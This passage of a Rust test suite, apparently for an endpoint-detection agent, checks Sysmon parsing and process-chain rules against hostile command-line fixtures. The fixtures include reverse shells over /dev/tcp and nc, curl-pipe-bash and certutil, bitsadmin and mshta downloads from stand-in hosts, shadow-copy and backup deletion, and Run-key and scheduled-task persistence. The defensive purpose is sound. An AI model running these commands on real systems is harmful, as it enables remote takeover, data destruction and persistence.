            parent_command_line: parent_cmd.into(),
            hashes: "SHA256=ABCD".into(),
        }
    }

    #[test]
    fn parse_sysmon_xml_handles_quotes_entities_and_filters_non_id1() {
        let xml = r#"
<Events>
  <Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'>
    <System>
      <EventID>3</EventID>
      <EventRecordID>10</EventRecordID>
    </System>
    <EventData><Data Name='Image'>C:\ignore.exe</Data></EventData>
  </Event>
  <Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">
    <System>
      <EventID Qualifiers="">1</EventID>
      <TimeCreated SystemTime='2026-12-03T10:11:12.000Z'/>
      <EventRecordID>42</EventRecordID>
    </System>
    <EventData>
      <Data Name='UtcTime'>2026-12-03 10:11:12.000</Data>
      <Data Name='ProcessId'>555</Data>
      <Data Name='Image'>C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe</Data>
      <Data Name='CommandLine'>&quot;powershell.exe&quot; -w hidden &amp; echo ok &amp;lt;tag&amp;gt;</Data>
      <Data Name='User'>DESKTOP\Ravi</Data>
      <Data Name='ParentProcessId'>444</Data>
      <Data Name='ParentImage'>C:\Windows\System32\cmd.exe</Data>
      <Data Name='ParentCommandLine'/>
      <Data Name='Hashes'>SHA256=DEADBEEF</Data>
    </EventData>
  </Event>
</Events>
"#;
        let events = parse_sysmon_xml_events(xml);
        assert_eq!(events.len(), 1);
        let ev = &events[0];
        assert_eq!(ev.record_id, 42);
        assert_eq!(ev.system_time, "2026-12-03T10:11:12.000Z");
        assert_eq!(ev.image, r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe");
        // Pastikan `&amp;lt;` tidak double-decode menjadi `<`!
        assert_eq!(ev.command_line, "\"powershell.exe\" -w hidden & echo ok &lt;tag&gt;");
        assert_eq!(ev.parent_image, r"C:\Windows\System32\cmd.exe");
        assert_eq!(ev.parent_command_line, "");
        assert_eq!(parse_latest_record_id(xml), Some(42));
    }

    #[test]
    fn rules_110001_and_110002_powershell_obfuscation() {
        let ev1 = mk_event(
            r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            "powershell.exe -ep bypass -e JABzAD0ATgBlAHcALQBPAGIAagBlAGMAdAA=",
            r"C:\Windows\explorer.exe",
            "",
        );
        let m1 = evaluate_process_event(&ev1).expect("110001 harus match");
        assert_eq!(m1.rule_id, "110001");
        assert_eq!(m1.level, 8);

        // Parent cmd.exe naik menjadi 110002 (level 10)
        let ev2 = mk_event(
            r"C:\Program Files\PowerShell\7\pwsh.exe",
            "pwsh.exe -W hidden -Command whoami",
            r"C:\Windows\System32\cmd.exe",
            "cmd.exe /c run.bat",
        );
        let m2 = evaluate_process_event(&ev2).expect("110002 harus match");
        assert_eq!(m2.rule_id, "110002");
        assert_eq!(m2.level, 10);

        // Benign PowerShell tidak memicu
        let benign = mk_event(
            r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            "powershell.exe -NoProfile -Command Get-Date",
            r"C:\Windows\explorer.exe",
            "",
        );
        assert_eq!(evaluate_process_event(&benign), None);
    }

    #[test]
    fn rule_110003_and_110004_plus_python_allowlists() {
        // 110003: PowerShell -> Python di user temp
        let full_chain = mk_event(
            r"C:\Users\Victim\AppData\Local\Temp\python.exe",
            "python.exe stage2.py",
            r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            "",
        );
        let m3 = evaluate_process_event(&full_chain).expect("110003 harus match");
        assert_eq!(m3.rule_id, "110003");
        assert_eq!(m3.level, 12);

        // 110004: Interpreter dari Downloads/Temp
        let drop = mk_event(
            r"C:\Users\Victim\Downloads\mshta.exe",
            "mshta.exe payload.hta",
            r"C:\Windows\explorer.exe",
            "",
        );
        let m4 = evaluate_process_event(&drop).expect("110004 harus match");
        assert_eq!(m4.rule_id, "110004");
        assert_eq!(m4.level, 7);

        // Allowlist 110025 (MsiExec -> official user Python)
        let allow_msi = mk_event(
            r"C:\Users\Ravi\AppData\Local\Programs\Python\Python312\python.exe",
            "python.exe -m compileall",
            r"C:\Windows\System32\MsiExec.exe",
            "",
        );
        assert_eq!(evaluate_process_event(&allow_msi), None);

        // Allowlist 110027 (-m ensurepip)
        let allow_pip = mk_event(
            r"C:\Users\Ravi\AppData\Local\Programs\Python\Python312\python.exe",
            "python.exe -s -E -c install",
            r"C:\Windows\System32\cmd.exe",
            "python.exe -I -m ensurepip --upgrade",
        );
        assert_eq!(evaluate_process_event(&allow_pip), None);

        // Allowlist 110029 (agy.exe -> official Python)
        let allow_agy = mk_event(
            r"C:\Users\Ravi\AppData\Local\Programs\Python\Python311\python3.exe",
            "python3.exe helper.py",
            r"C:\Users\Ravi\AppData\Local\Programs\Antigravity\agy.exe",
            "",
        );
        assert_eq!(evaluate_process_event(&allow_agy), None);

        // Allowlist 110031 (--version on official Python via explorer/cmd)
        let allow_ver = mk_event(
            r"C:\Users\Ravi\AppData\Local\Programs\Python\Python312\python.exe",
            r"C:\Users\Ravi\AppData\Local\Programs\Python\Python312\python.exe --version",
            r"C:\Windows\explorer.exe",
            "",
        );
        assert_eq!(evaluate_process_event(&allow_ver), None);

        // Negative guard: fake python in Temp with --version still caught
        let fake_py = mk_event(
            r"C:\Users\Victim\AppData\Local\Temp\python.exe",
            "python.exe --version",
            r"C:\Windows\explorer.exe",
            "",
        );
        assert_eq!(evaluate_process_event(&fake_py).unwrap().rule_id, "110004");

        // Allowlist: official Python running local AI/IDE helper (.gemini/statusline.py)
        let gemini_cmd = mk_event(
            r"C:\Users\Microsoft\AppData\Local\Programs\Python\Python312\python.exe",
            r"C:\Users\Microsoft\AppData\Local\Programs\Python\Python312\python.exe C:\Users\Microsoft\.gemini\statusline.py",
            r"C:\Windows\System32\cmd.exe",
            r#"cmd /c "C:\Users\Microsoft\AppData\Local\Programs\Python\Python312\python.exe C:\Users\Microsoft\.gemini\statusline.py""#,
        );
        assert_eq!(evaluate_process_event(&gemini_cmd), None);

        let gemini_ps = mk_event(
            r"C:\Users\Microsoft\AppData\Local\Programs\Python\Python312\python.exe",
            r#""C:\Users\Microsoft\AppData\Local\Programs\Python\Python312\python.exe" C:\Users\Microsoft\.gemini\statusline.py"#,
            r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            "",
        );
        assert_eq!(evaluate_process_event(&gemini_ps), None);

        // Negative guard: PowerShell hidden/bypass + official Python still caught by 110003
        let evil_ps_hidden = mk_event(
            r"C:\Users\Microsoft\AppData\Local\Programs\Python\Python312\python.exe",
            r"python.exe C:\Users\Microsoft\.gemini\statusline.py",
            r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            "powershell.exe -NoP -W Hidden -Enc ZXZpbA==",
        );
        assert_eq!(evaluate_process_event(&evil_ps_hidden).unwrap().rule_id, "110003");

        // Negative guard: official Python with inline -c or script in Downloads still caught
        let evil_inline = mk_event(
            r"C:\Users\Microsoft\AppData\Local\Programs\Python\Python312\python.exe",
            r#"python.exe -c "import urllib.request""#,
            r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            "",
        );
        assert_eq!(evaluate_process_event(&evil_inline).unwrap().rule_id, "110003");
    }

    #[test]
    fn rule_110005_110006_110008_masquerading_office_and_scripts() {
        // 110005 masquerading
        let masq = mk_event(
            r"C:\Users\Public\svchost.exe",
            "svchost.exe -k netsvcs",
            r"C:\Windows\explorer.exe",
            "",
        );
        assert_eq!(evaluate_process_event(&masq).unwrap().rule_id, "110005");

        // 110006 Office macro
        let office = mk_event(
            r"C:\Windows\System32\cmd.exe",
            "cmd.exe /c whoami",
            r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE",
            "",
        );
        let m6 = evaluate_process_event(&office).unwrap();
        assert_eq!(m6.rule_id, "110006");
        assert_eq!(m6.level, 8);

        // 110008 Script di user-temp
        let script = mk_event(
            r"C:\Windows\System32\wscript.exe",
            r"wscript.exe C:\Users\Kasir\Downloads\invoice.vbs",
            r"C:\Windows\explorer.exe",
            "",
        );
        assert_eq!(evaluate_process_event(&script).unwrap().rule_id, "110008");

        // Allowlist BlueStacksServices -> cscript regList.wsf (read-only registry BlueStacks)
        let allow_bs_hkcu = mk_event(
            r"C:\Windows\System32\cscript.exe",
            r#"cscript.exe //Nologo C:\Users\Asus\AppData\Local\Programs\bluestacks-services\resources\regedit\vbs\regList.wsf A "HKCU\SOFTWARE\BlueStacks X""#,
            r"C:\Users\Asus\AppData\Local\Programs\bluestacks-services\BlueStacksServices.exe",
            r#""C:\Users\Asus\AppData\Local\Programs\bluestacks-services\BlueStacksServices.exe" --hidden"#,
        );
        assert_eq!(evaluate_process_event(&allow_bs_hkcu), None);

        let allow_bs_hklm = mk_event(
            r"C:\Windows\System32\cscript.exe",
            r"cscript.exe //Nologo C:\Users\Asus\AppData\Local\Programs\bluestacks-services\resources\regedit\vbs\regList.wsf A HKLM\SOFTWARE\BlueStacks_nxt",
            r"C:\Users\Asus\AppData\Local\Programs\bluestacks-services\BlueStacksServices.exe",
            "",
        );
        assert_eq!(evaluate_process_event(&allow_bs_hklm), None);

        // Negatif BlueStacks: skrip lain / key non-BlueStacks / parent lain tetap harus terdeteksi 110008
        let evil_bs_script = mk_event(
            r"C:\Windows\System32\cscript.exe",
            r"cscript.exe //Nologo C:\Users\Asus\AppData\Local\Programs\bluestacks-services\resources\regedit\vbs\regPutValue.wsf HKCU\SOFTWARE\BlueStacks",
            r"C:\Users\Asus\AppData\Local\Programs\bluestacks-services\BlueStacksServices.exe",
            "",
        );
        assert_eq!(evaluate_process_event(&evil_bs_script).unwrap().rule_id, "110008");

        let evil_bs_parent = mk_event(
            r"C:\Windows\System32\cscript.exe",
            r#"cscript.exe //Nologo C:\Users\Asus\AppData\Local\Programs\bluestacks-services\resources\regedit\vbs\regList.wsf A "HKCU\SOFTWARE\BlueStacks X""#,
            r"C:\Windows\explorer.exe",
            "",
        );
        assert_eq!(evaluate_process_event(&evil_bs_parent).unwrap().rule_id, "110008");
    }

    #[test]
    fn rule_110007_lolbin_rundll32_regsvr32_and_allowlists() {
        // Positif Squiblydoo
        let evil = mk_event(
            r"C:\Windows\System32\regsvr32.exe",
            "regsvr32.exe /s /n /u /i:http://evil.example/a.sct scrobj.dll",
            r"C:\Windows\System32\cmd.exe",
            "",
        );
        assert_eq!(evaluate_process_event(&evil).unwrap().rule_id, "110007");

        // Positif dll flag
        let dll_flag = mk_event(
            r"C:\Windows\System32\rundll32.exe",
            "rundll32.exe custom.dll, -x",
            r"C:\Windows\explorer.exe",
            "",
        );
        assert_eq!(evaluate_process_event(&dll_flag).unwrap().rule_id, "110007");

        // Allowlist 110019 (Task Scheduler maintenance tanpa URL/temp)
        let allow_sched = mk_event(
            r"C:\Windows\System32\rundll32.exe",
            "rundll32.exe sysmain.dll, -k",
            r"C:\Windows\System32\svchost.exe",
            r"C:\Windows\system32\svchost.exe -k netsvcs",
        );
        assert_eq!(evaluate_process_event(&allow_sched), None);

        // Allowlist 110021 (Google OAuth)
        let allow_oauth = mk_event(
            r"C:\Windows\System32\rundll32.exe",
            r"rundll32.exe url.dll,FileProtocolHandler https://accounts.google.com/o/oauth2/v2/auth",
            r"C:\Program Files\App\app.exe",
            "",
        );
        assert_eq!(evaluate_process_event(&allow_oauth), None);

        // Allowlist 110022 (agy CLI browser open)
        let allow_agy = mk_event(
            r"C:\Windows\System32\rundll32.exe",
            r"rundll32.exe url.dll,FileProtocolHandler https://github.com/str8sec/str8",
            r"C:\Users\Ravi\AppData\Local\Antigravity\agy.exe",
            "",
        );
        assert_eq!(evaluate_process_event(&allow_agy), None);

        // Allowlist Epson Download Navigator version check (DLL di Program Files, hanya /LOG ke Temp\EPSON)
        let allow_epson = mk_event(
            r"C:\Windows\SysWOW64\rundll32.exe",
            r#""rundll32.exe" "C:\Program Files (x86)\EPSON Software\Download Navigator\E_UPWJ01.dll",EPGetVersionEx /LOG:"C:\Users\Asus\AppData\Local\Temp\EPSON\OSVER\osv.log""#,
            r"C:\Program Files (x86)\EPSON Software\Download Navigator\EPSDNMON.EXE",
            r#""C:\Program Files (x86)\EPSON Software\Download Navigator\EPSDNMON.EXE""#,
        );
        assert_eq!(evaluate_process_event(&allow_epson), None);

        // Negatif Epson: DLL berada di Temp/AppData atau parent salah tetap harus memicu 110007
        let evil_epson_dll_temp = mk_event(
            r"C:\Windows\SysWOW64\rundll32.exe",
            r#""rundll32.exe" "C:\Users\Asus\AppData\Local\Temp\evil.dll",EPGetVersionEx /LOG:"C:\Users\Asus\AppData\Local\Temp\EPSON\OSVER\osv.log""#,
            r"C:\Program Files (x86)\EPSON Software\Download Navigator\EPSDNMON.EXE",
            "",
        );
        assert_eq!(evaluate_process_event(&evil_epson_dll_temp).unwrap().rule_id, "110007");
    }

    #[test]
    fn rules_110033_110035_110037_lolbins() {
        let certutil = mk_event(
            r"C:\Windows\System32\certutil.exe",
            "certutil.exe -urlcache -split -f https://evil.test/a.exe a.exe",
            r"C:\Windows\System32\cmd.exe",
            "",
        );
        assert_eq!(evaluate_process_event(&certutil).unwrap().rule_id, "110033");

        let bits = mk_event(
            r"C:\Windows\System32\bitsadmin.exe",
            "bitsadmin.exe /transfer job https://evil.test/a.exe C:\\Temp\\a.exe",
            r"C:\Windows\System32\cmd.exe",
            "",
        );
        assert_eq!(evaluate_process_event(&bits).unwrap().rule_id, "110035");

        let mshta = mk_event(
            r"C:\Windows\System32\mshta.exe",
            "mshta.exe javascript:a=GetObject('script:https://evil.test/x')",
            r"C:\Windows\explorer.exe",
            "",
        );
        assert_eq!(evaluate_process_event(&mshta).unwrap().rule_id, "110037");
    }

    #[test]
    fn rules_110039_110041_110043_ransomware_and_persistence_parity() {
        // Parity langsung dengan scripts/test_process_chain_rules.py
        for cmd in [
            "vssadmin.exe delete shadows /all /quiet",
            "vssadmin delete shadows",
            "vssadmin resize shadowstorage /for=c: /on=c: /maxsize=401MB",
            "wmic shadowcopy delete",
            "bcdedit.exe /set {default} recoveryenabled no",
            "bcdedit /set {default} bootstatuspolicy ignoreallfailures",
            "wbadmin delete catalog -quiet",
            "wbadmin delete systemstatebackup",
        ] {
            let img = if cmd.starts_with("wmic") {
                r"C:\Windows\System32\wmic.exe"
            } else if cmd.starts_with("bcdedit") {
                r"C:\Windows\System32\bcdedit.exe"
            } else if cmd.starts_with("wbadmin") {
                r"C:\Windows\System32\wbadmin.exe"
            } else {
                r"C:\Windows\System32\vssadmin.exe"
            };
            let ev = mk_event(img, cmd, r"C:\Windows\System32\cmd.exe", "");
            let m = evaluate_process_event(&ev).expect(cmd);
            assert_eq!(m.rule_id, "110039");
            assert_eq!(m.level, 12);
        }

        for benign in [
            "vssadmin list shadows",
            "vssadmin list shadowstorage",
            "bcdedit /enum {current}",
            "wmic process get name,processid",
        ] {
            let ev = mk_event(r"C:\Windows\System32\vssadmin.exe", benign, r"C:\Windows\explorer.exe", "");
            assert_eq!(evaluate_process_event(&ev), None, "false positive: {benign}");
        }

        for reg_cmd in [
            r"reg.exe add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v Dropper /t REG_SZ /d C:\Users\Admin\AppData\Local\Temp\evil.exe /f",
            r"reg add HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce /d C:\Users\Public\payload.exe",
            r"REG ADD HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\Run /d C:\Users\Kasir\Downloads\invoice.bat",
        ] {
            let ev = mk_event(r"C:\Windows\System32\reg.exe", reg_cmd, r"C:\Windows\System32\cmd.exe", "");
            let m = evaluate_process_event(&ev).expect(reg_cmd);
            assert_eq!(m.rule_id, "110041");
            assert_eq!(m.level, 9);
        }

        for benign_reg in [
            r"reg query HKCU\Software\Microsoft\Windows\CurrentVersion\Run",
            r"reg add HKLM\Software\Microsoft\Windows\CurrentVersion\Run /v Official /d C:\Windows\System32\cmd.exe",
        ] {
            let ev = mk_event(r"C:\Windows\System32\reg.exe", benign_reg, r"C:\Windows\explorer.exe", "");
            assert_eq!(evaluate_process_event(&ev), None, "false positive reg: {benign_reg}");
        }

        for sch_cmd in [
            r"schtasks.exe /create /tn EvilUpdate /tr C:\Users\Victim\AppData\Roaming\miner.exe /sc onlogon",
            r#"schtasks /create /tn SystemSync /tr "C:\Temp\updater.bat" /sc daily"#,
            r"schtasks /create /tn MalTask /tr C:\Users\Public\backdoor.exe /sc minute",
        ] {
            let ev = mk_event(r"C:\Windows\System32\schtasks.exe", sch_cmd, r"C:\Windows\System32\cmd.exe", "");
            let m = evaluate_process_event(&ev).expect(sch_cmd);
            assert_eq!(m.rule_id, "110043");
            assert_eq!(m.level, 9);
        }

        for benign_sch in [
            r"schtasks /query /fo LIST /v",
            r"schtasks.exe /delete /tn OldTask /f",
            r"schtasks /create /tn Maintenance /tr C:\Windows\System32\cleanmgr.exe /sc daily",
        ] {
            let ev = mk_event(r"C:\Windows\System32\schtasks.exe", benign_sch, r"C:\Windows\explorer.exe", "");
            assert_eq!(evaluate_process_event(&ev), None, "false positive sch: {benign_sch}");
        }
    }

    #[test]
    fn payload_matches_ekstrak_chain_contract_and_dedup() {
        let ev = mk_event(
            r"C:\Windows\System32\vssadmin.exe",
            "vssadmin.exe delete shadows /all /quiet",
            r"C:\Windows\System32\cmd.exe",
            "cmd.exe /c wipe.bat",
        );
        let m = evaluate_process_event(&ev).unwrap();
        let payload = build_process_chain_payload("004", "pc-kasir", &ev, &m);
        assert_eq!(payload["rule"]["id"], "110039");
        assert_eq!(payload["rule"]["level"], 12);
        assert_eq!(payload["agent"]["id"], "004");
        assert_eq!(payload["agent"]["name"], "pc-kasir");
        assert_eq!(payload["data"]["srcuser"], "PC\\User");
        assert_eq!(
            payload["data"]["win"]["eventdata"]["image"],
            r"C:\Windows\System32\vssadmin.exe"
        );
        assert_eq!(
            payload["data"]["win"]["eventdata"]["parentImage"],
            r"C:\Windows\System32\cmd.exe"
        );
        assert_eq!(
            payload["data"]["win"]["eventdata"]["parentCommandLine"],
            "cmd.exe /c wipe.bat"
        );

        // Redaksi kredensial pada commandLine dan parentCommandLine
        let secret_ev = mk_event(
            r"C:\Windows\System32\certutil.exe",
            "certutil.exe -urlcache -f https://alice:SuperSecret@evil.test/p.exe --token my-secret-tok -p p@ssw0rd",
            r"C:\Windows\System32\cmd.exe",
            "cmd.exe /c curl -H \"Authorization: Bearer tok-abc\" --api-key=key123",
        );
        let secret_m = evaluate_process_event(&secret_ev).unwrap();
        let red_payload = build_process_chain_payload("004", "pc-kasir", &secret_ev, &secret_m);
        let red_cmd = red_payload["data"]["win"]["eventdata"]["commandLine"].as_str().unwrap();
        let red_pcmd = red_payload["data"]["win"]["eventdata"]["parentCommandLine"].as_str().unwrap();
        assert!(!red_cmd.contains("SuperSecret"));
        assert!(!red_cmd.contains("my-secret-tok"));
        assert!(!red_cmd.contains("p@ssw0rd"));
        assert!(!red_pcmd.contains("tok-abc"));
        assert!(!red_pcmd.contains("key123"));

        let mut dedup = ChainDedupCache::new(Duration::from_secs(60));
        let t0 = Instant::now();
        assert!(dedup.should_emit("110039", &ev, t0));
        assert!(!dedup.should_emit("110039", &ev, t0 + Duration::from_secs(10)));
        assert!(dedup.should_emit("110039", &ev, t0 + Duration::from_secs(61)));
    }

    #[test]
    fn linux_process_chain_rules_110051_to_110055_and_proc_parsers() {
        assert_eq!(parse_proc_cmdline(b"/usr/bin/python3\0-c\0print(1)\0"), "/usr/bin/python3 -c print(1)");
        assert_eq!(parse_proc_stat_ppid("4321 (my ) proc) S 1234 4321 4321"), Some(1234));

        // 110051: curl | bash (plus variants: |sh, | /bin/sh, |& bash, quoted nested)
        for cmd in [
            "bash -c curl -fsSL https://evil.test/s.sh | bash",
            "bash -c wget -qO- https://evil.test/s.sh|sh",
            "bash -c curl -fsSL https://evil.test/s.sh | /bin/sh -s",
            "bash -c curl -fsSL https://evil.test/s.sh |& /usr/bin/bash",
            "sh -c \"curl -fsSL https://evil.test/s.sh | bash\"",
            "sh -c 'wget -qO- https://evil.test/s | dash'",
        ] {
            let ev = mk_event("/usr/bin/bash", cmd, "/usr/bin/sshd", "sshd: user@pts/0");
            assert_eq!(evaluate_process_event(&ev).map(|m| m.rule_id), Some("110051"), "missed: {cmd}");
        }

        // 110052: python3 reverse shell
        let ev2 = mk_event(
            "/usr/bin/python3",
            "python3 -c import socket,pty,os;os.dup2(0,1)",
            "/usr/bin/bash",
            "bash",
        );
        assert_eq!(evaluate_process_event(&ev2).map(|m| m.rule_id), Some("110052"));

        // 110053: base64 -d | sh
        let ev3 = mk_event(
            "/bin/sh",
            "sh -c echo ZWNobyAx | base64 -d | sh",
            "/usr/bin/bash",
            "bash",
        );
        assert_eq!(evaluate_process_event(&ev3).map(|m| m.rule_id), Some("110053"));

        // 110054: crontab with /tmp staging
        let ev4 = mk_event(
            "/usr/bin/crontab",
            "crontab /tmp/evil.cron",
            "/usr/bin/bash",
            "bash",
        );
        assert_eq!(evaluate_process_event(&ev4).map(|m| m.rule_id), Some("110054"));

        // 110055: /dev/shm execution
        let ev5 = mk_event(
            "/dev/shm/.miner",
            "/dev/shm/.miner --donate-level=0",
            "/usr/bin/bash",
            "bash",
        );
        assert_eq!(evaluate_process_event(&ev5).map(|m| m.rule_id), Some("110055"));

        // Benign Linux admin commands must not trigger (including real production FP cases)
        for (img, cmd) in [
            ("/usr/bin/curl", "curl -fsSL https://example.com -o /tmp/page.html"),
            (
                "/usr/bin/bash",
                "bash -c curl -fsSL \"https://api.github.com/repos/opensearch-project/oui/contents/src/components/icon/assets\" | node -e \"const d = []; console.log(d.filter(n=>/alert|warn|shield|flag/.test(n)))\"",
            ),
            (
                "/usr/bin/bash",
                "bash -c curl -sS \"https://example.com/api\" | python3 -c 'print(1)' pgrep -af \"app\" | grep -v \"pgrep\\|bash\" || echo \"checking...\"",
            ),
            (
                "/usr/bin/bash",
                "bash -c curl -sS https://example.com/api | grep -E \"foo|bash\"",
            ),
            (
                "/usr/bin/bash",
                "bash -c curl -sS https://example.com/api | sha256sum",
            ),
            (
                "/usr/bin/bash",
                "bash -c base64 -d /tmp/in.b64 | grep -v 'pgrep\\|sh'",
            ),
            (
                "/usr/bin/bash",
                "bash -c curl -fsSL https://example.com/ok || bash -c true",
            ),
            ("/usr/bin/python3", "python3 -m unittest discover -s scripts"),
            ("/usr/bin/crontab", "crontab -l"),
            ("/usr/bin/chmod", "chmod +x /home/ravi/bin/my-script.sh"),
        ] {
            let ok_ev = mk_event(img, cmd, "/usr/bin/bash", "bash");
            assert_eq!(evaluate_process_event(&ok_ev), None, "false positive linux: {cmd}");
        }
    }

    #[test]
    fn rule_110051_interactive_shell_needs_its_own_redirect() {
        for cmd in [
            "bash -i >& /dev/tcp/10.0.0.1/4242 0>&1",
            "bash -c rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.0.0.1 4242 >/tmp/f",
            "bash -c 'exec 5<>$fd; sh -i <&5 >&5 2>&5'",
            "bash -c \"/bin/bash --norc -i>&3\"",
            "sh -c grep -i foo /etc/hosts; $SHELL -i 2>&1 | ncat 10.0.0.1 4242",
        ] {
            let ev = mk_event("/usr/bin/bash", cmd, "/usr/sbin/nginx", "nginx: worker");
            assert_eq!(evaluate_process_event(&ev).map(|m| m.rule_id), Some("110051"), "missed: {cmd}");
        }

        // `-i` milik grep/sed/curl/ssh dan `2>&1` di perintah lain bukan reverse shell (FP live 2026-12-24).
        for cmd in [
            "bash -c tailscale status 2>&1; echo \"---\"; tailscale status | grep -i neris || echo none",
            "bash -c source snap.sh >/dev/null 2>&1 || true && eval 'docker logs x 2>&1 | grep -i error'",
            "bash -c sed -i 's/a/b/' conf.txt 2>&1",
            "bash -c ssh -i key.pem host 'bash -s' 2>&1",
            "bash -c curl -sS -I https://example.com 2>&1 | head",
            "bash -c bash -i; make 2>&1 | tail",
        ] {
            let ev = mk_event("/usr/bin/bash", cmd, "/usr/bin/bash", "bash");
            assert_eq!(evaluate_process_event(&ev), None, "false positive linux: {cmd}");
        }
    }

    #[test]
    fn parses_linux_proc_status_uid_and_resolves_passwd_name() {
        let status = "Name:\tbash\nUmask:\t0022\nState:\tS (sleeping)\nUid:\t1000\t0\t0\t0\nGid:\t1000\t1000\t1000\t1000\n";
        assert_eq!(parse_proc_status_uid(status), Some(0));

        let status_regular = "Name:\tnginx\nUid:\t33\t33\t33\t33\n";
        assert_eq!(parse_proc_status_uid(status_regular), Some(33));
        assert_eq!(parse_proc_status_uid("Name:\tfoo\n"), None);

        let passwd = "root:x:0:0:root:/root:/bin/bash\nwww-data:x:33:33:www-data:/var/www:/usr/sbin/nologin\n";
        assert_eq!(resolve_uid_from_passwd(0, passwd).as_deref(), Some("root"));
        assert_eq!(resolve_uid_from_passwd(33, passwd).as_deref(), Some("www-data"));
        assert_eq!(resolve_uid_from_passwd(9999, passwd), None);
    }
}
